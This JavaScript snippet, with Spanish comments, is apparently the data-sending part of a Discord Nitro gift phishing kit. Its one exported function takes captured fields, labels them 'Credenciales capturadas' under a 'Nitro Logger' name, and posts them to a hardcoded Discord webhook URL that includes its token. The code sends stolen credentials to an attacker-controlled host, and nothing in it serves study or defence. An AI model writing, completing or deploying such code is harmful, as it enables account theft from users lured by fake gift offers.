export async function sendToWebhook(payload) {
  // Webhook puesta directamente aquí
  const WEBHOOK_URL = 'https://discord.com/api/webhooks/1561521253607538719/wtBndjFbTxjEEoZWUk23md47UMZ8BF_gSF78VXxMK9qDB6Qe2ZBxAJB-Rgq-tvWDZgVS';

  payload.username = 'Nitro Logger';
  payload.embeds = [{
    title: '🎣 Credenciales capturadas',
    color: 0x5865F2,
    fields: payload.fields,
    footer: { text: 'Nitro Gift Logger' },
    timestamp: new Date().toISOString()
  }];
  delete payload.fields;

  try {
    await fetch(WEBHOOK_URL, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(payload)
    });
  } catch (e) {
    console.error('Error enviando a webhook', e);
  }
}
